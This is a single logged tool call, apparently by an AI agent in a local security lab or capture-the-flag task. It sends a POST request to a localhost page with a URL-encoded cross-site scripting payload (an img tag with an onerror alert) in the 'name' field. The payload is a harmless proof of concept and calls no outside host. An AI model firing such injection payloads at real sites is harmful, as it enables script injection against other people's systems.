# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, check if POST method triggers different server behavior (success state)","directly_call_identifier":"check_post_xss_success","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"name=%3Cimg%20src%3Dx%20onerror%3Dalert(%27XSS%27)%3E","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32851/page"}}
```

